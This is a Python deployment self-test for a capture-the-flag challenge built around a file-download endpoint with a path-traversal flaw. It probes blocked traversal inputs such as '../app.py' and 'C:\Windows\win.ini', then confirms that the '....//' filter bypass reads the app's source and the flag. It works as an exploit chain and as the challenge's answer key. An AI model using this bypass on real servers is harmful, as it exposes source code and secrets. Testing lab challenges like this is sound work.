# -*- coding: utf-8 -*-
"""部署自检：确认题目健康、漏洞可打、防护边界正常。

用法:  python selftest.py [base_url]
"""
import html as H
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000").rstrip("/")
FLAG_RE = re.compile(r"flag\{[^}]+\}")
results = []


def get(path):
    try:
        with urllib.request.urlopen(BASE + path, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, repr(e)


def check(name, cond, detail=""):
    results.append((name, cond, detail))
    print("%s  %-42s %s" % ("PASS" if cond else "FAIL", name, detail))


def qf(name):
    return "/download?file=" + urllib.parse.quote(name, safe="")


def main():
    st, body = get("/")
    check("首页 200", st == 200, "http %s" % st)
    check("首页有档案列表", "公开档案" in body)
    check("源码注释泄露实现", "replace" in body and "os.path.join" in body)

    st, body = get("/robots.txt")
    check("robots.txt 提示 /data", st == 200 and "Disallow: /data" in body)

    st, body = get("/data")
    check("/data 直连被 403", st == 403, "http %s" % st)

    st, body = get(qf("public/readme.txt"))
    check("公开档案可下载", st == 200 and "档案中心说明" in body, "http %s" % st)

    st, body = get(qf("data/meta.json"))
    check("诱饵 meta.json 可读", st == 200 and "admin_token" in body, "http %s" % st)

    st, body = get(qf("../app.py"))
    check("裸 ../ 被清洗(404)", st == 404 and "清洗后" in body, "http %s" % st)

    st, body = get(qf("C:\\Windows\\win.ini"))
    check("绝对路径/盘符被挡(400)", st == 400, "http %s" % st)

    st, body = get(qf("..\\app.py"))
    check("反斜杠路径被挡(400)", st == 400, "http %s" % st)

    st, body = get(qf("....//app.py"))
    check("....// 绕过成功读到源码", st == 200 and "FLAG_FILE" in body, "http %s" % st)
    body = H.unescape(body)

    m = re.search(r'FLAG_FILE\s*=\s*"([^"]+)"', body)
    check("源码暴露 flag 文件名", bool(m), m.group(1) if m else "")

    if m:
        st, body = get(qf(m.group(1)))
        flag = FLAG_RE.search(body)
        check("拿到 flag", st == 200 and bool(flag), flag.group(0) if flag else "http %s" % st)

    bad = [n for n, ok, _ in results if not ok]
    print()
    print("%d/%d 通过%s" % (len(results) - len(bad), len(results),
                          "" if not bad else "，失败项: " + ", ".join(bad)))
    return 0 if not bad else 1


if __name__ == "__main__":
    sys.exit(main())
